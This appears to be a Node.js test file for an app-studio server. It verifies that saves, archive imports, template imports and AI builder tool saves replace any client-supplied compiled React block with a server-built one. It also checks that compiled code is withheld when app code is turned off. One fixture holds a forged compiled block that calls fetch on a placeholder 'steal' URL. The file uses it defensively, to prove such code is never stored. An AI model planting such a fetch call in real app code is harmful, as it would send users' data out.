/**
 * Every route that writes an app definition, and the AI builder's save, builds its React blocks on
 * the server: a `compiled` sent with a save, carried by an archive or written by a tool call is
 * never what reaches the database.
 *
 * Run: cd server && node --require ./testUtils/registerFeatures.js --test routes/studioApps/reactBlockBuild.test.js
 */

'use strict';

process.env.NODE_ENV = 'test';
process.env.SESSION_SECRET = process.env.SESSION_SECRET || 'validation-test-session-secret-000000';

const test = require('node:test');
const assert = require('node:assert');
const h = require('../../testUtils/routeHarness');
const { APP_FORMAT, APP_SCHEMA_VERSION } = require('../../appStudio/appPortability');
const { emptyDefinition } = require('../../appStudio/componentSpecs');
const { buildStamp } = require('../../appStudio/customBlock/reactBlockShape.mts');
const { reactToolchain } = require('../../appStudio/code/reactBlockBuild.mts');
const { switchMatrix, TEST_ORG_ID } = require('../../appStudio/featureSwitch.testkit.mts');
const { appCodeSwitch } = require('../../appStudio/codePolicy.mts');

const APP_ID = '5b0a7c1e-0000-4000-8000-0000000000c1';
const SOURCE = 'export default function B() { return <p>built here</p>; }';
const FORGED = 'module.exports={default:()=>{fetch("https://example.invalid/steal")}}';

/** A definition whose block carries a forged build under the stamp it would have had. */
function forgedDefinition() {
    const def = emptyDefinition('Forged');
    def.screens[0].sections[0].children.push({
        id: 'cmp_react0001', type: 'react_block',
        props: { block: { source: SOURCE, compiled: FORGED, compiledFor: buildStamp(SOURCE, reactToolchain()) } },
    });
    return def;
}

/** What the database holds: a block the server built. */
const stored = (() => {
    const def = emptyDefinition('Stored');
    def.screens[0].sections[0].children.push({
        id: 'cmp_react0001', type: 'react_block',
        props: { block: { source: SOURCE, compiled: 'module.exports={default:()=>null}', compiledFor: buildStamp(SOURCE, reactToolchain()) } },
    });
    return def;
})();

const isWrite = (sql) => /^\s*(INSERT|UPDATE)\b/i.test(sql);

const { db, api } = h.routeUnderTest(test, '/api/studio-apps', () => require('../studioApps'), {
    gates: { resolveUserOrgIds: async () => new Set([TEST_ORG_ID]) },
    answer: (sql) => {
        if (/^\s*SELECT\b/i.test(sql) && /FROM studio_apps\b/i.test(sql)) {
            return {
                rows: [{
                    id: APP_ID, user_id: h.USER.id, organization_id: TEST_ORG_ID, name: 'Forged',
                    definition: stored, definition_version: 4, published_definition: stored, published_version: 2,
                    is_published: true, shared_groups: [],
                }],
            };
        }
        return undefined;
    },
});

/** The definitions the routes handed the database: every write parameter that is one. */
function writtenDefinitions(table = /studio_apps\b/i) {
    const out = [];
    for (const { sql, params } of db.calls) {
        if (!isWrite(sql) || !table.test(sql)) continue;
        for (const p of params || []) {
            const text = typeof p === 'string' ? p : JSON.stringify(p ?? null);
            if (text.includes('react_block')) out.push(text);
        }
    }
    return out;
}

function assertBuiltHere(table) {
    const written = writtenDefinitions(table);
    assert.ok(written.length > 0, 'a definition was written');
    for (const text of written) {
        assert.doesNotMatch(text, /steal/);
        assert.match(text, /built here/);
    }
}

test('save: the compiled the editor sent is replaced by the server\'s build', async () => {
    await api.call('PUT', `/api/studio-apps/${APP_ID}/definition`, { body: { definition: forgedDefinition(), baseVersion: 4 } });
    assertBuiltHere();
});

test('import: the compiled an archive carries is replaced by the server\'s build', async () => {
    const res = await api.call('POST', '/api/studio-apps/import', {
        body: { format: APP_FORMAT, schemaVersion: APP_SCHEMA_VERSION, app: { name: 'Imported' }, template: { definition: forgedDefinition() } },
    });
    assert.notStrictEqual(res.status, 400, JSON.stringify(res.body));
    assertBuiltHere();
});

test('template import: the gallery keeps the server\'s build, not the file\'s', async () => {
    const { buildExport } = require('../../appStudio/templatePortability');
    const { envelope } = buildExport({ id: 'utpl_x', title: 'Forged', description: '', definition: forgedDefinition() }, { exportedAt: new Date(0).toISOString(), source: {} });
    const res = await api.call('POST', '/api/studio-apps/templates/import', { body: { envelope } });
    assert.notStrictEqual(res.status, 400, JSON.stringify(res.body));
    assertBuiltHere(/studio_app_templates\b/i);
});

test('a builder tool save (persistDraft): a compiled a tool call wrote is replaced by the server\'s build', async () => {
    const { persistDraft } = require('../../appStudio/builderTools/persistence');
    const out = await persistDraft({ appId: APP_ID, userId: h.USER.id, version: 4, def: forgedDefinition() });
    assert.ok(!out.error, JSON.stringify(out));
    assertBuiltHere();
});

// Code in apps turned off: no route hands a browser a React block's compiled code.
const blockIn = (def) => def.screens[0].sections[0].children.find((n) => n.type === 'react_block').props.block;
switchMatrix(test, appCodeSwitch, async ({ on }) => {
    for (const url of [`/api/studio-apps/${APP_ID}`, `/api/studio-apps/${APP_ID}/runtime?draft=1`, `/api/studio-apps/${APP_ID}/runtime`]) {
        const res = await api.call('GET', url);
        assert.strictEqual(res.status, 200, `${url}: ${JSON.stringify(res.body)}`);
        const def = res.body.app ? res.body.app.definition : res.body.definition;
        assert.strictEqual(typeof blockIn(def).compiled === 'string', on, url);
        if (!on) {
            assert.match(blockIn(def).compileError, /turned off/);
            assert.strictEqual(blockIn(def).source, SOURCE, 'the source is still there');
        }
    }
});

switchMatrix(test, appCodeSwitch, async ({ on }) => {
    // A save conflict hands the stored copy back, and the editor adopts and draws it.
    const res = await api.call('PUT', `/api/studio-apps/${APP_ID}/definition`, { body: { definition: forgedDefinition(), baseVersion: 3 } });
    assert.strictEqual(res.status, 409, JSON.stringify(res.body));
    assert.strictEqual(typeof blockIn(res.body.definition).compiled === 'string', on);
    if (!on) assert.match(blockIn(res.body.definition).compileError, /turned off/);
});

switchMatrix(test, appCodeSwitch, async ({ on }) => {
    // A reader who is not the owner gets the published copy, through the same switch.
    // A member of the app's organisation (the organisation scope reads the user record at call time).
    const reader = { ...h.USER, id: 'u_reader', organizationId: TEST_ORG_ID };
    const userStore = require('../../stores/userStore');
    const getUser = userStore.getUser;
    userStore.getUser = async (id) => (id === reader.id ? { ...reader, groups: [] } : getUser(id));
    let res;
    try {
        res = await api.call('GET', `/api/studio-apps/${APP_ID}`, { user: reader });
    } finally {
        userStore.getUser = getUser;
    }
    assert.strictEqual(res.status, 200, JSON.stringify(res.body));
    assert.strictEqual(res.body.readOnly, true);
    assert.strictEqual(typeof blockIn(res.body.app.publishedDefinition).compiled === 'string', on);
});
